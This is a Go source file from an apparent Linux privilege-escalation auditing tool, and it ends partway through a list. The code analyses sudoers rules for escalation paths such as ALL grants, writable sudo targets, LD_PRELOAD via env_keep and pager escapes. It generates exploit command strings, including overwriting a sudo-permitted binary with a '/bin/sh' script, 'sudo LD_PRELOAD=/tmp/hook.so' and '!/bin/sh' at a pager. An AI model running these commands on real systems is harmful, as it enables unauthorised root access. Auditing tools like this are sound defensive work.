package sudorules

import (
	"path"
	"sort"
	"strconv"
	"strings"
	"syscall"

	"linumerator/checks/pkg/gtfobins"
	"linumerator/checks/probe"
)

// Check reports sudo rules that let a non-root account run a command that
// escalates - to root, or to another ordinary user named in the run-as list.
func Check() (bool, string) { return scanSudo(probe.System()) }

// CheckPreload reports the LD_PRELOAD/LD_LIBRARY_PATH-through-sudo weakness: when
// env_keep preserves the loader variables, any command a user may run as another
// account becomes arbitrary code execution as that account.
func CheckPreload() (bool, string) { return scanPreload(probe.System()) }

func scanSudo(t probe.Target) (bool, string) {
	policy := Parse(t)
	if !policy.Readable {
		// Password-gated sudo (Payday): the sudoers file is unreadable and
		// "sudo -n -l" needs a password, so no passwordless rule can be confirmed.
		// Note the admin-group concept as context only - membership of
		// sudo/wheel/admin means sudo likely works but requires a password, which
		// is NOT a passwordless escalation and is never reported as a finding
		// (LESSONS-LEARNED section 3).
		return probe.Unavailable("/etc/sudoers is not readable and 'sudo -n -l' gave nothing" +
			" (it needs a password, or sudo is unavailable); run as root, or run 'sudo -l' by hand." +
			" If the current account is in sudo/wheel/admin, sudo likely works but is password-gated;" +
			" that is not a passwordless escalation - confirm it interactively")
	}

	findings := sudoersExposureFindings(t)
	for i, rule := range policy.Rules {
		for _, victim := range victims(rule) {
			for _, cmnd := range rule.Cmnds {
				// Last-match-wins: a later (or same-rule) "!cmd" for an overlapping
				// user cancels this grant, so a denied command is not reported.
				if deniedLater(policy, i, rule, cmnd.Spec) {
					continue
				}
				for _, u := range rule.Users {
					// NOEXEC/INTERCEPT (per-command, a global "Defaults noexec", a
					// "Defaults:user noexec" for this invoker, or a "Defaults!cmd
					// noexec" for this command) blocks a known program from exec()ing a
					// shell - unless the command carries an explicit EXEC: tag, which
					// re-enables exec even under a global noexec. It is applied INSIDE
					// commandCaps, to the GTFOBins/pager break-outs only - never to an
					// ALL grant or a writable-binary finding, where the attacker chooses
					// the program and needs no exec of their own.
					noExec := effectiveNoExec(t, policy, u, cmnd)
					caps := commandCapsFor(t, u, cmnd.Spec, victim, noExec)
					if len(caps) == 0 && !noExec {
						// A readable sudo-permitted shell script that calls a relative
						// command, when the invoker controls PATH (no secure_path and PATH
						// kept, or setenv), is a PATH hijack (Previse, pathenv.go). Only reached when the command is not otherwise a
						// break-out or a writable target, and not blocked by NOEXEC.
						caps = relativeCommandCaps(t, policy, u, cmnd, victim)
					}
					if len(caps) == 0 {
						continue
					}
					for _, actor := range actors(t, policy, []string{u}, victim, cmnd.NoPasswd) {
						findings = append(findings, probe.Finding{
							Path:         policy.Source,
							Evidence:     evidence(actor, cmnd.Spec, victim, cmnd.NoPasswd),
							Actor:        actor,
							Gains:        victim,
							Capabilities: caps,
						})
					}
				}
			}
		}
	}
	// Git-hook escalation (sudo git pull/merge/checkout/...): a separate pass, so
	// it can set its own severity (LOW when git's safe.directory check makes it
	// unconfirmed) rather than going through the capability model.
	findings = append(findings, gitHookFindings(t, policy)...)

	if len(findings) == 0 && policy.Partial {
		return probe.Unavailable(partialMsg)
	}
	stampSudoConfirm(findings, policy.Source)
	return probe.Verdict(t.Report(dedupeAndSort(findings)))
}

// stampSudoConfirm gives the rule-based findings (those anchored on the sudoers
// source, not a writable file) a confirm command the invoking account can run to
// see the grant for itself. The writable-sudoers finding keeps the default
// `namei -l`, because there the file's mode IS the precondition.
func stampSudoConfirm(findings []probe.Finding, source string) {
	for i := range findings {
		if findings[i].Confirm == "" && findings[i].Path == source {
			findings[i].Confirm = "sudo -n -l   # lists the commands this account may run, and as whom"
		}
	}
}

// partialMsg explains an "error" verdict when only readable drop-ins were
// analysed: the rules in the unreadable files are unknown, so "false" would
// overstate the result.
const partialMsg = "/etc/sudoers is not readable and 'sudo -n -l' gave nothing; only readable /etc/sudoers.d files" +
	" were analysed, so rules in the unreadable files are unknown; run as root, or run 'sudo -l' by hand"

func scanPreload(t probe.Target) (bool, string) {
	policy := Parse(t)
	if !policy.Readable {
		return probe.Unavailable("/etc/sudoers is not readable and 'sudo -n -l' gave nothing" +
			" (it needs a password, or sudo is unavailable); run as root, or run 'sudo -l' by hand")
	}
	var findings []probe.Finding
	for _, rule := range policy.Rules {
		if len(rule.Cmnds) == 0 {
			continue
		}
		// Whether LD_PRELOAD survives into a command is a property of the user
		// RUNNING sudo (env_keep / Defaults setenv are per-invoker) and of the
		// individual command (a SETENV: tag). So evaluate each user of the rule
		// separately; preloadVector says whether that user can inject the loader
		// variable and, if so, by which route (for the evidence) and into which
		// command (the example to run).
		for _, u := range rule.Users {
			if cmnd, why, ok := preloadVector(t, policy, u, rule); ok {
				for _, victim := range victims(rule) {
					for _, actor := range actors(t, policy, []string{u}, victim, rule.NoPasswd) {
						findings = append(findings, probe.Finding{
							Path:     policy.Source,
							Evidence: actor + " may run a command as " + victim + ", and " + why,
							Actor:    actor,
							Gains:    victim,
							Effect:   "load a crafted library into such a command and run code as " + victim,
							Command:  "remove LD_PRELOAD from env_keep (and any Defaults setenv / SETENV: tag) for this rule, or drop the rule",
							Exploit:  preloadHook + "; sudo " + runAsFlag(victim) + "LD_PRELOAD=/tmp/hook.so " + cmnd,
						})
					}
				}
			}
			// The interpreter variables (PYTHONPATH, PERL5LIB, ...): reported only
			// when a permitted command actually runs the matching interpreter.
			findings = append(findings, interpVarFindings(t, policy, u, rule)...)
		}
	}
	if len(findings) == 0 {
		if policy.Partial {
			return probe.Unavailable(partialMsg)
		}
		return false, "Not exploitable"
	}
	stampSudoConfirm(findings, policy.Source)
	return probe.Verdict(t.Report(dedupeAndSort(findings)))
}

// preloadVector reports whether the given sudoers user can force LD_PRELOAD into a
// command this rule grants, and if so returns the command to run as the example
// (firstWord of the matching spec) and a phrase naming the route (for the finding
// evidence). There are three independent routes, all ending in the same exploit
// (sudo LD_PRELOAD=/tmp/hook.so <cmd>):
//
//   - env_keep preserves LD_PRELOAD across sudo (global, or scoped to this user);
//   - "Defaults setenv" lets the invoker set any variable on the command line
//     (global, or scoped to this user), even without env_keep;
//   - the command carries a SETENV: tag, which does the same for that command only.
//
// "!env_reset" is deliberately NOT a route: sudo strips LD_* even with env_reset
// off, so it is not exploitable and must not be flagged.
func preloadVector(t probe.Target, policy Policy, rawUser string, rule Rule) (cmnd, why string, ok bool) {
	if preloadKeptForUser(t, policy, rawUser) {
		return firstWord(rule.Cmnds[0].Spec), "env_keep preserves LD_PRELOAD", true
	}
	if setenvForUser(t, policy, rawUser) {
		return firstWord(rule.Cmnds[0].Spec),
			"Defaults setenv lets the caller pass LD_PRELOAD on the sudo command line", true
	}
	for _, c := range rule.Cmnds {
		if c.Setenv {
			return firstWord(c.Spec),
				"the command is tagged SETENV, letting the caller pass LD_PRELOAD", true
		}
	}
	return "", "", false
}

// preloadKeptForUser reports whether LD_PRELOAD (or LD_LIBRARY_PATH) survives into
// a command run by the given sudoers user token, via env_keep.
func preloadKeptForUser(t probe.Target, policy Policy, rawUser string) bool {
	return flagForUser(t, rawUser, policy.PreloadKept, policy.PreloadScopes)
}

// setenvForUser reports whether "Defaults setenv" is in effect for the given
// sudoers user token, letting that invoker pass LD_PRELOAD (and any variable) on
// the sudo command line even without env_keep.
func setenvForUser(t probe.Target, policy Policy, rawUser string) bool {
	return flagForUser(t, rawUser, policy.SetenvKept, policy.SetenvScopes)
}

// flagForUser resolves a per-invoker boolean Defaults setting (env_keep-preload or
// setenv) for one sudoers user token, honouring "Defaults:scope" overrides of the
// global value. A scoped "Defaults:user" (or ":%group", or ":ALL") overrides the
// global for that user; more specific scopes win over less specific ones.
func flagForUser(t probe.Target, rawUser string, global bool, scopes map[string]bool) bool {
	rawUser = strings.TrimSpace(rawUser)
	// An exact scope token - a user, or a %group used verbatim in both the
	// Defaults scope and the rule - is the most specific match.
	if v, ok := scopes[rawUser]; ok {
		return v
	}
	// An individual user also inherits a scope aimed at a group they belong to.
	if rawUser != "ALL" && !strings.HasPrefix(rawUser, "%") {
		for scope, v := range scopes {
			if !strings.HasPrefix(scope, "%") {
				continue
			}
			group := strings.TrimPrefix(strings.TrimPrefix(scope, "%"), "#")
			for _, m := range t.GroupMembers(group) {
				if m == rawUser {
					return v
				}
			}
		}
	}
	// "Defaults:ALL" applies to every invoking user.
	if v, ok := scopes["ALL"]; ok {
		return v
	}
	return global
}

// effectiveNoExec reports whether exec break-outs are blocked for a command run by
// a given invoking user. A per-command EXEC: tag re-enables exec even under a
// global or scoped noexec; otherwise noexec is in effect if the command is tagged
// NOEXEC/INTERCEPT, a "Defaults:user noexec" applies to this invoker (global,
// group or ALL scope), or a "Defaults!cmd noexec" applies to this command.
func effectiveNoExec(t probe.Target, policy Policy, user string, cmnd Cmnd) bool {
	if cmnd.ExecExplicit {
		return false
	}
	if cmnd.NoExec {
		return true
	}
	if flagForUser(t, user, policy.GlobalNoExec, policy.NoExecScopes) {
		return true
	}
	if v, ok := policy.NoExecCmds[strings.TrimSpace(cmnd.Spec)]; ok {
		return v
	}
	return false
}

// deniedLater reports whether a grant of spec by the rule at grantIdx is cancelled
// by a "!cmd" denial - in the same rule or a later one (last-match-wins) - for an
// overlapping set of users. Only an exact spec match, or a blanket "!ALL", counts,
// so a partial denial (ALL minus one command) does not hide the remaining grant.
func deniedLater(policy Policy, grantIdx int, grant Rule, spec string) bool {
	spec = strings.TrimSpace(spec)
	for j := grantIdx; j < len(policy.Rules); j++ {
		other := policy.Rules[j]
		if !usersOverlap(grant.Users, other.Users) {
			continue
		}
		for _, d := range other.Denied {
			if d = strings.TrimSpace(d); d == spec || d == "ALL" {
				return true
			}
		}
	}
	return false
}

// usersOverlap reports whether two user lists can name the same invoker, by exact
// token or because either is "ALL".
func usersOverlap(a, b []string) bool {
	set := map[string]bool{}
	for _, u := range a {
		set[strings.TrimSpace(u)] = true
	}
	for _, u := range b {
		u = strings.TrimSpace(u)
		if u == "ALL" || set["ALL"] || set[u] {
			return true
		}
	}
	return false
}

// victims returns the accounts a rule escalates to: its run-as list, defaulting
// to root, with "ALL" resolved to root (the strongest reachable identity).
func victims(rule Rule) []string {
	if rule.RunAsSelf {
		// "(:group)": the command runs as the INVOKER, only the group changes. There
		// is no run-as-user escalation, so T-01 reports nothing (a group-privilege
		// change would be a separate, accurate finding).
		return nil
	}
	if len(rule.RunAs) == 0 {
		return []string{"root"} // sudo's default run-as is root
	}
	seen := map[string]bool{}
	var out []string
	for _, r := range rule.RunAs {
		r = strings.TrimSpace(r)
		if r == "ALL" || r == "" {
			r = "root"
		}
		if !seen[r] {
			seen[r] = true
			out = append(out, r)
		}
	}
	return out
}

// actors turns a rule's user list into the audiences that actually gain the
// victim's privileges: the victim itself, root and UID-0 accounts are excluded.
//
// Admin-group members (sudo/wheel/admin/root, explicit or primary GID) are
// excluded only when the grant adds nothing they do not already have. Their own
// "ALL" grant normally needs their password, so a password-required grant is
// nothing new; but a NOPASSWD grant of a break-out or writable command is a
// passwordless root path for them, unless they already hold a NOPASSWD grant of
// ALL commands as root (VM-confirmed 2026-12-31: `sudo -n find ... -exec id -u`
// gave 0 while `sudo -n id` asked for a password). noPasswd is whether THIS
// grant needs no password.
func actors(t probe.Target, policy Policy, users []string, victim string, noPasswd bool) []string {
	admins := t.AdminUsers() // sudo/wheel/admin/root members (explicit + primary GID)
	nothingNew := func(u string) bool {
		if !admins[u] {
			return false
		}
		if hasAllAsRoot(t, policy, u, true) {
			return true // already passwordless root for anything
		}
		// A password-required grant adds nothing to the admin's own ALL grant. When
		// only drop-ins were readable (Partial) that grant cannot be seen, so it is
		// assumed, as sudo/wheel/admin membership normally carries it.
		return !noPasswd && (policy.Partial || hasAllAsRoot(t, policy, u, false))
	}
	seen := map[string]bool{}
	var out []string
	add := func(s string) {
		if s != "" && !seen[s] {
			seen[s] = true
			out = append(out, s)
		}
	}

	for _, u := range users {
		u = resolveUIDToken(t, strings.TrimSpace(u))
		switch {
		case u == "ALL":
			add("any user with sudo access")
		case strings.HasPrefix(u, "%"):
			group := strings.TrimPrefix(u, "%")
			if strings.HasPrefix(group, "#") {
				if gid, err := strconv.Atoi(group[1:]); err == nil {
					if name := t.GroupName(gid); name != "" {
						group = name
					}
				}
			}
			all := t.UnprivilegedMembers(group)
			var members []string
			for _, m := range all {
				if m == victim || nothingNew(m) {
					continue
				}
				if acc, ok := t.AccountByName(m); ok && acc.UID == 0 {
					continue
				}
				members = append(members, m)
			}
			switch {
			case len(members) > 0:
				add("group " + group + " (" + strings.Join(members, ", ") + ")")
			case len(all) == 0 && !probe.AdminGroups[group]:
				// A latent misconfiguration: nobody is in the group yet, but
				// anyone added to it gets the grant. Worth reporting, honestly labelled.
				add("members of group " + group + " (no members currently)")
			default:
				// every current member already holds what this grant gives
			}
		case u == "root":
			continue
		default:
			if nothingNew(u) {
				continue // already holds this through an admin group's own grant
			}
			if acc, ok := t.AccountByName(u); ok && acc.UID == 0 {
				continue // another root-equivalent account
			}
			if u == victim {
				continue // no gain impersonating yourself
			}
			add("user " + u)
		}
	}
	return out
}

// resolveUIDToken turns a sudoers "#uid" user token into the account name, when
// the uid is in the target's passwd file; anything else is returned unchanged.
func resolveUIDToken(t probe.Target, u string) string {
	if !strings.HasPrefix(u, "#") {
		return u
	}
	uid, err := strconv.Atoi(u[1:])
	if err != nil {
		return u
	}
	if name := t.UserName(uid); name != "" {
		return name
	}
	return u
}

// hasAllAsRoot reports whether user already holds a grant of ALL commands as root
// (directly, through a %group they belong to, or through ALL), not cancelled by a
// later "!ALL". With noPasswdOnly, only a NOPASSWD grant counts: such a user gains
// nothing new from any further grant.
func hasAllAsRoot(t probe.Target, policy Policy, user string, noPasswdOnly bool) bool {
	for i, r := range policy.Rules {
		if !ruleNamesUser(t, r, user) || !runsAsRoot(r) {
			continue
		}
		for _, c := range r.Cmnds {
			if strings.TrimSpace(c.Spec) == "ALL" && (c.NoPasswd || !noPasswdOnly) && !deniedLater(policy, i, r, "ALL") {
				return true
			}
		}
	}
	return false
}

// ruleNamesUser reports whether a rule's user list covers user: by name, #uid,
// ALL, "the current user" (sudo -l, which only lists the caller's own rules), or
// a %group / %#gid they belong to.
func ruleNamesUser(t probe.Target, r Rule, user string) bool {
	for _, tok := range r.Users {
		tok = resolveUIDToken(t, strings.TrimSpace(tok))
		switch {
		case tok == user || tok == "ALL" || tok == "the current user":
			return true
		case strings.HasPrefix(tok, "%"):
			group := strings.TrimPrefix(tok, "%")
			if strings.HasPrefix(group, "#") {
				if gid, err := strconv.Atoi(group[1:]); err == nil {
					group = t.GroupName(gid)
				}
			}
			for _, m := range t.GroupMembers(group) {
				if m == user {
					return true
				}
			}
		}
	}
	return false
}

// runsAsRoot reports whether a rule lets its users run commands as root.
func runsAsRoot(r Rule) bool {
	for _, v := range victims(r) {
		if v == "root" || v == "#0" {
			return true
		}
	}
	return false
}

// CommandCaps reports the capabilities a command spec ("prog [args]") grants when
// run as victim through a sudo-like tool, reusing T-01's full analysis: GTFOBins
// break-outs gated by the pinned-argument logic (argsControllable / arg-agnostic
// pagers and editors), systemctl/journalctl pager escapes, and a writable target
// binary. It is exported for the doas check (T-16); noExec mirrors a NOEXEC setting.
func CommandCaps(t probe.Target, spec, victim string, noExec bool) []probe.Capability {
	return commandCapsFor(t, "", spec, victim, noExec)
}

// commandCapsFor returns the capabilities a sudo command spec grants invoker as
// victim, or nil if it is not exploitable. Three ways it can be exploitable:
// "ALL" (any command), a known GTFOBins program, or a binary the invoker can
// overwrite (they then control what sudo runs as the victim). When invoker is
// empty or "ALL", any non-victim writer matches.
func commandCapsFor(t probe.Target, invoker, cmnd, victim string, noExec bool) []probe.Capability {
	cmnd = strings.TrimSpace(cmnd)
	if cmnd == "ALL" {
		// ALL lets the attacker choose which program sudo runs, so NOEXEC/INTERCEPT
		// does not defuse it: they pick one that needs no exec of its own (tee, dd, a
		// setuid syscall), or take the root shell, whose builtins and redirections
		// still work. Reported in full, never filtered.
		return []probe.Capability{gtfobins.ShellCommandAsAll(victim)}
	}

	// A "sudoedit <path>" grant lets the caller edit the listed file(s) as the victim.
	// It is not an exec (NOEXEC does not apply) and firstWord is neither an absolute
	// path nor a GTFOBins name, so it must be handled before those branches.
	if fw := firstWord(cmnd); fw == "sudoedit" || strings.HasSuffix(fw, "/sudoedit") {
		return sudoeditCaps(t, cmnd, victim)
	}

	// A known GTFOBins program, or systemctl/journalctl's pager, breaks out by the
	// program exec()ing a shell - exactly what NOEXEC/INTERCEPT blocks. So these, and
	// only these, are filtered under noExec; the in-process capabilities (file
	// read/write, dlopen) survive. GTFOBins break-outs assume the attacker controls
	// the arguments, so a pinned spec is consulted only when the arguments are
	// controllable (argsControllable) or it still reaches a pager.
	var caps []probe.Capability
	if argsControllable(cmnd) {
		caps = gtfobins.SudoCapabilities(cmnd, victim)
	} else if cap, ok := pagerBreakout(cmnd, victim); ok {
		caps = []probe.Capability{cap}
	}
	if noExec {
		caps = withoutExecCaps(caps)
	}
	if len(caps) > 0 {
		return caps
	}

	// A writable target binary is exploitable regardless of NOEXEC: the attacker's
	// replacement file IS the code sudo runs as the victim, so it need not exec
	// anything of its own. Reached when the program is not a known break-out, or when
	// noExec filtered all of its exec-only capabilities away.
	bin := firstWord(cmnd)
	if strings.HasPrefix(bin, "/") {
		if perm, ok, _ := t.StatFile(bin); ok {
			// Writable BY SOMEONE OTHER THAN THE VICTIM (and overlapping the
			// rule's invoker when known): only then does overwriting the binary
			// escalate. A binary writable only by the victim itself (or only by
			// an unrelated user whose home dir blocks traversal) is no escalation.
			if f, writable := t.WritableFor(perm, victim, ""); writable && invokerCanAccess(t, invoker, perm, f.Actor, victim) {
				runas := ""
				if victim != "" && victim != "root" && victim != "ALL" {
					runas = "-u " + victim + " "
				}
				cmd := "printf '#!/bin/sh\\n/bin/sh' > " + bin + "; chmod +x " + bin + "; sudo " + runas + bin
				return []probe.Capability{{Kind: "shell", Command: cmd}}
			}
		} else if cap, ok := missingTargetCap(t, invoker, bin, victim); ok {
			// The sudo-permitted path does not exist yet, but its nearest existing
			// ancestor directory lets the actor create it (Nibbles): they plant the
			// script, then sudo runs it as the victim.
			return []probe.Capability{cap}
		}
	}
	return nil
}

// missingTargetCap handles a sudo-permitted absolute program path that does not
// yet exist. If the nearest existing ancestor directory lets the invoker (or any
// non-victim when invoker is unset/ALL) create entries, the actor can create the
// missing file (making any intervening directories), so sudo will run
// attacker-controlled code as the victim. Returns a shell capability, or ok=false
// when no ancestor is creatable.
func missingTargetCap(t probe.Target, invoker, bin, victim string) (probe.Capability, bool) {
	dir := path.Dir(bin)
	for dir != "/" && dir != "." && dir != "" {
		if perm, err := t.Stat(dir); err == nil {
			if !perm.IsDir {
				return probe.Capability{}, false // an existing non-directory in the path: cannot create under it
			}
			f, creatable := t.CanCreateIn(dir, victim, "")
			if !creatable || !invokerCanAccess(t, invoker, perm, f.Actor, victim) {
				return probe.Capability{}, false
			}
			runas := ""
			if victim != "" && victim != "root" && victim != "ALL" {
				runas = "-u " + victim + " "
			}
			cmd := "mkdir -p " + path.Dir(bin) + "; printf '#!/bin/sh\\n/bin/sh' > " + bin +
				"; chmod +x " + bin + "; sudo " + runas + bin + "   # sudo target does not exist; create it under writable " + dir
			return probe.Capability{Kind: "shell", Command: cmd}, true
		}
		dir = path.Dir(dir)
	}
	return probe.Capability{}, false
}

// invokerCanAccess reports whether at least one account denoted by the sudoers
// invoker token (user name, #uid, %group or +netgroup) can write perm.Path (or
// create entries in it, for a directory) and can traverse to it. When invoker is
// empty, "ALL", or "the current user" (the sudo -l fallback), any non-victim
// writer matches.
//
// The decision is made from the path's own ownership and mode for each candidate
// account, NOT from fActor alone: WritersReach names a single audience and, when
// a group or the world can also write, it names that audience instead of the
// owner. Trusting fActor dropped an invoker-owned 0775 sudo target (VM-confirmed
// 2026-12-31). fActor is still consulted for the audiences the mode bits cannot
// show (named POSIX ACL users and groups).
func invokerCanAccess(t probe.Target, invoker string, perm probe.Permission, fActor, victim string) bool {
	invoker = strings.TrimSpace(invoker)
	if invoker == "" || invoker == "ALL" || invoker == "the current user" {
		return true
	}
	if strings.HasPrefix(invoker, "+") {
		return true // a netgroup cannot be resolved from local files: keep, do not hide
	}

	var candidates []string
	var invokerGroup string
	switch {
	case strings.HasPrefix(invoker, "%"):
		group := strings.TrimPrefix(invoker, "%")
		if strings.HasPrefix(group, ":") {
			return true // %:nonunix_group (sudo's non-Unix group plugin): not resolvable locally
		}
		if strings.HasPrefix(group, "#") {
			if gid, err := strconv.Atoi(group[1:]); err == nil {
				if name := t.GroupName(gid); name != "" {
					group = name
				} else {
					return true // a gid absent from /etc/group (LDAP/SSSD): keep
				}
			}
		}
		invokerGroup = group
		if _, ok := t.GroupByName(group); !ok {
			return true // unknown group (e.g. LDAP/SSSD): do not hide a possible escalation
		}
		candidates = t.GroupMembers(group)
		if len(candidates) == 0 {
			// Empty group (latent grant): keep if world-writable or writable by
			// this same group; reject if only an unrelated owner/user can write.
			return worldModeWrite(perm) ||
				(perm.Group == invokerGroup && groupModeWrite(perm)) ||
				fActor == "any user on the system" ||
				strings.HasSuffix(fActor, "and any other user") ||
				fActor == "members of group "+invokerGroup
		}
	case strings.HasPrefix(invoker, "#"):
		uid, err := strconv.Atoi(invoker[1:])
		if err != nil {
			return true
		}
		name := t.UserName(uid)
		if name == "" {
			return true // a uid absent from /etc/passwd (LDAP/SSSD): keep, do not hide
		}
		candidates = []string{name}
	default:
		candidates = []string{invoker}
	}

	hasACL := pathHasACL(t, perm.Path)
	// A named ACL group the local files cannot resolve (an LDAP/SSSD gid) may
	// include any candidate: its membership is invisible here, so it is kept
	// rather than hidden (VM-verified 2026-12-31: g:25002:rwx on a NOPASSWD
	// target, a local invoker with that LDAP group as a supplementary group).
	unresolvedACLGroup := false
	if hasACL {
		if g, ok := t.ACLWriteGrants(perm); ok {
			for _, name := range g.Groups {
				if probe.IsUnresolvedID(name) {
					unresolvedACLGroup = true
				}
			}
		}
	}
	for _, u := range candidates {
		if u == victim || u == "root" {
			continue
		}
		if _, reachable := t.Reach(perm.Path, probe.Audience{Users: []string{u}}, victim); !reachable {
			continue
		}
		if unresolvedACLGroup || invokerWritesByMode(t, u, perm, hasACL) || actorCovers(t, u, perm, fActor) {
			return true
		}
	}
	return false
}

// worldModeWrite reports whether the "other" bits let any user write perm (for a
// directory, write AND search, which creating an entry needs).
func worldModeWrite(perm probe.Permission) bool {
	return perm.WorldWritable() && (!perm.IsDir || perm.Mode&0o001 != 0)
}

// groupModeWrite is worldModeWrite for the owning group's bits.
func groupModeWrite(perm probe.Permission) bool {
	return perm.GroupWritable() && (!perm.IsDir || perm.Mode&0o010 != 0)
}

// invokerWritesByMode reports whether user can write perm from its ownership and
// mode bits: as its owner (who can always chmod and rewrite it), through the
// world bits, or as a member of its owning group. A group-writable path whose
// group is not in the local files (a directory-service group) is kept, since the
// user may belong to it. Under a POSIX ACL the group bits are the mask, not the
// owning group's permission, so the owning-group test is left to actorCovers
// (which WritersReach resolved from the ACL itself).
func invokerWritesByMode(t probe.Target, user string, perm probe.Permission, hasACL bool) bool {
	if perm.Owner != "" && perm.Owner == user {
		return true
	}
	if worldModeWrite(perm) {
		return true
	}
	if hasACL || !groupModeWrite(perm) {
		return false
	}
	if perm.Group == "" {
		return true // gid with no local name: possibly a directory-service group the user is in
	}
	if _, ok := t.GroupByName(perm.Group); !ok {
		return true
	}
	for _, m := range t.GroupMembers(perm.Group) {
		if m == user {
			return true
		}
	}
	return false
}

// actorCovers reports whether user falls inside the single writer audience
// WritersReach rendered as fActor. It is how ACL-only grants (named users, or
// named groups merged into the audience) are matched.
func actorCovers(t probe.Target, user string, perm probe.Permission, fActor string) bool {
	inList := func(name string, list []string) bool {
		for _, item := range list {
			if item == name {
				return true
			}
		}
		return false
	}
	switch {
	case fActor == "any user on the system" || strings.HasSuffix(fActor, "and any other user"):
		return true
	case strings.HasPrefix(fActor, "its owner "):
		return user == strings.TrimPrefix(fActor, "its owner ")
	case strings.HasPrefix(fActor, "members of group "):
		group := strings.TrimPrefix(fActor, "members of group ")
		if _, ok := t.GroupByName(group); !ok {
			return true // a directory-service group (or "gid N"): membership not provable locally
		}
		return inList(user, t.GroupMembers(group))
	case strings.HasPrefix(fActor, "user "):
		return user == strings.TrimPrefix(fActor, "user ")
	case strings.HasPrefix(fActor, "users "):
		body := strings.TrimPrefix(fActor, "users ")
		truncated := false
		if idx := strings.Index(body, " and "); idx >= 0 && strings.HasSuffix(body, " more") {
			truncated = true
			body = body[:idx]
		}
		for _, part := range strings.Split(body, ",") {
			if strings.TrimSpace(part) == user {
				return true
			}
		}
		return truncated && (userHasModeWrite(t, user, perm) || pathHasACL(t, perm.Path))
	}
	return false
}

// userHasModeWrite reports whether user holds write permission on perm from its
// POSIX mode bits and ownership alone (requiring execute/search for directories).
func userHasModeWrite(t probe.Target, user string, perm probe.Permission) bool {
	if perm.Owner == user {
		return true
	}
	if perm.WorldWritable() && (!perm.IsDir || perm.Mode&0o001 != 0) {
		return true
	}
	if perm.GroupWritable() && (!perm.IsDir || perm.Mode&0o010 != 0) && perm.Group != "" {
		for _, m := range t.GroupMembers(perm.Group) {
			if m == user {
				return true
			}
		}
	}
	return false
}

// pathHasACL reports whether a path carries a POSIX access ACL.
func pathHasACL(t probe.Target, absolute string) bool {
	sz, err := syscall.Getxattr(t.Path(absolute), "system.posix_acl_access", nil)
	return err == nil && sz > 0
}

// argAgnosticBreakout lists programs whose interactive shell escape works no
// matter which arguments are pinned - pagers and editors that drop to a shell
// from their own UI. For these, pinned arguments do not defuse the break-out.
var argAgnosticBreakout = map[string]bool{
	"less": true, "more": true, "most": true, "pg": true, "man": true,
	"vi": true, "vim": true, "view": true, "rvim": true, "rview": true,
	"nvim": true, "ex": true, "ed": true,
}

// argsControllable reports whether a sudoers command spec lets the attacker choose
// the program's arguments: no arguments are pinned, a wildcard lets them supply
// their own, or the program breaks out regardless of its arguments.
func argsControllable(cmnd string) bool {
	prog := firstWord(cmnd)
	rest := strings.TrimSpace(strings.TrimPrefix(strings.TrimSpace(cmnd), prog))
	if rest == "" {
		return true // bare program: sudo allows any arguments
	}
	if strings.ContainsAny(cmnd, "*?[") {
		return true // a wildcard lets the attacker pass their own arguments
	}
	return argAgnosticBreakout[strings.ToLower(path.Base(prog))]
}

// systemctlPagerSub lists the systemctl subcommands that print to a pager. The
// action subcommands (restart, start, stop, enable, ...) produce no pager, so a
// rule pinned to one of those - e.g. "systemctl restart nginx" - is not a
// break-out and must not be flagged.
var systemctlPagerSub = map[string]bool{
	"status": true, "show": true, "cat": true, "help": true,
	"list-units": true, "list-unit-files": true, "list-sockets": true,
	"list-timers": true, "list-dependencies": true, "list-jobs": true,
	"list-machines": true, "list-automounts": true, "list-paths": true,
}

// pagerBreakout reports the pager escape for systemctl/journalctl invoked with
// pinned arguments. Both send output through $PAGER (less by default), and from
// less a shell escapes with "!/bin/sh". This works regardless of which arguments
// are pinned, as long as the invocation actually reaches the pager. It is defused
// by "--no-pager", and by secure-mode paging - newer systemd sets
// SYSTEMD_PAGERSECURE when invoked under sudo, older does not - so we report it as
// the conservative choice and note the version caveat in the finding.
func pagerBreakout(cmnd, victim string) (probe.Capability, bool) {
	fields := strings.Fields(cmnd)
	if len(fields) == 0 {
		return probe.Capability{}, false
	}
	prog := strings.ToLower(path.Base(fields[0]))
	if !reachesPager(prog, fields[1:]) {
		return probe.Capability{}, false
	}
	runas := ""
	if victim != "" && victim != "root" && victim != "ALL" {
		runas = "-u " + victim + " "
	}
	return probe.Capability{
		Kind:    "inherit",
		Command: "sudo " + runas + cmnd + "   # at the pager prompt: !/bin/sh (needs a pager without secure mode)",
	}, true
}

// reachesPager reports whether a pinned systemctl/journalctl invocation produces
// pageable output (and so an escapable pager).
func reachesPager(prog string, args []string) bool {
	switch prog {
	case "journalctl":
		// journalctl pages almost any query; only --no-pager and a few maintenance
		// actions produce nothing to page.
		for _, a := range args {
			switch a {
			case "--no-pager", "--rotate", "--flush", "--sync", "--relinquish-var":
				return false
			}
			if strings.HasPrefix(a, "--vacuum") {
				return false
			}
		}
		return true
	case "systemctl":
		for _, a := range args {
			if a == "--no-pager" {
				return false
			}
		}
		for _, a := range args {
			if strings.HasPrefix(a, "-") {
				continue // skip options to find the subcommand
			}
			return systemctlPagerSub[a]
		}
		return false
	}
	return false
}

// withoutExecCaps drops the capabilities that work by spawning a new process,
// which NOEXEC blocks. In-process capabilities (file read/write, library load)
// are kept, because NOEXEC does not stop them.
func withoutExecCaps(caps []probe.Capability) []probe.Capability {
	var out []probe.Capability
	for _, c := range caps {
		switch c.Kind {
		case "shell", "command", "inherit", "reverse-shell", "bind-shell", "privilege-escalation":
			// All of these spawn a new process, which NOEXEC blocks. Library-load
			// (dlopen, no exec) and the file read/write capabilities survive.
			continue
		}
		out = append(out, c)
	}
	return out
}

func evidence(actor, cmnd, victim string, noPasswd bool) string {
	pw := "with their own password"
	if noPasswd {
		pw = "with no password"
	}
	return actor + " may run '" + cmnd + "' as " + victim + " " + pw
}

func runAsFlag(victim string) string {
	if victim == "" || victim == "root" {
		return ""
	}
	return "-u " + victim + " "
}

// sensitiveEditTargets are files (or path prefixes ending in "/") whose content decides
// what root runs or who can authenticate; sudoedit access to any of them as root is a
// root escalation.
var sensitiveEditTargets = []string{
	"/etc/sudoers", "/etc/sudoers.d/",
	"/etc/passwd", "/etc/shadow", "/etc/group", "/etc/gshadow",
	"/etc/crontab", "/etc/cron.d/", "/var/spool/cron/",
	"/etc/systemd/system/", "/usr/lib/systemd/system/", "/lib/systemd/system/",
	"/etc/profile", "/etc/profile.d/", "/etc/bash.bashrc", "/etc/environment",
	"/etc/ld.so.preload", "/etc/ld.so.conf", "/etc/ld.so.conf.d/",
	"/etc/pam.d/", "/etc/doas.conf", "/etc/ssh/sshd_config",
